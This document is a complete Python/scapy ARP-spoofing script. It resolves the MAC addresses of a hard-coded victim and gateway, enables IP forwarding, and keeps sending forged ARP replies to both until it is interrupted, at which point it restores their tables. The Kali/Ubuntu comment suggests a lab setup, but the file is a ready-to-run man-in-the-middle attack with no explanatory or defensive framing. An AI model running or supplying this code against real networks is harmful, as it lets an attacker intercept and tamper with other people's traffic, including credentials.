from scapy.all import *
import time
import os

VICTIM_IP  = "192.168.100.10"
GATEWAY_IP = "192.168.100.1"
IFACE      = "eth0"           # eth0 on Kali, enp0s3 on Ubuntu

def get_mac(ip):
    arp_req = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    pkt = broadcast / arp_req
    answered, _ = srp(pkt, timeout=2, iface=IFACE, verbose=False)
    if answered:
        return answered[0][1].hwsrc
    raise Exception(f"Could not resolve MAC for {ip}")

def spoof(target_ip, spoof_ip, target_mac):
    pkt = ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
    )
    send(pkt, iface=IFACE, verbose=False)

def restore(dest_ip, src_ip, dest_mac, src_mac):
    pkt = ARP(
        op=2,
        pdst=dest_ip,
        hwdst=dest_mac,
        psrc=src_ip,
        hwsrc=src_mac,
    )
    send(pkt, count=4, iface=IFACE, verbose=False)

print("[*] Resolving MACs...")
victim_mac  = get_mac(VICTIM_IP)
gateway_mac = get_mac(GATEWAY_IP)

print(f"[*] Victim  MAC : {victim_mac}")
print(f"[*] Gateway MAC : {gateway_mac}")
print("[*] Poisoning started. Press Ctrl+C to stop and restore.\n")

os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

sent = 0
try:
    while True:
        spoof(VICTIM_IP,  GATEWAY_IP, victim_mac)
        spoof(GATEWAY_IP, VICTIM_IP,  gateway_mac)
        sent += 2
        print(f"\r[*] Packets sent: {sent}", end="")
        time.sleep(1.5)

except KeyboardInterrupt:
    print("\n\n[!] Restoring ARP tables...")
    restore(VICTIM_IP,  GATEWAY_IP, victim_mac,  gateway_mac)
    restore(GATEWAY_IP, VICTIM_IP,  gateway_mac, victim_mac)
    print("[*] Done. ARP tables restored.")
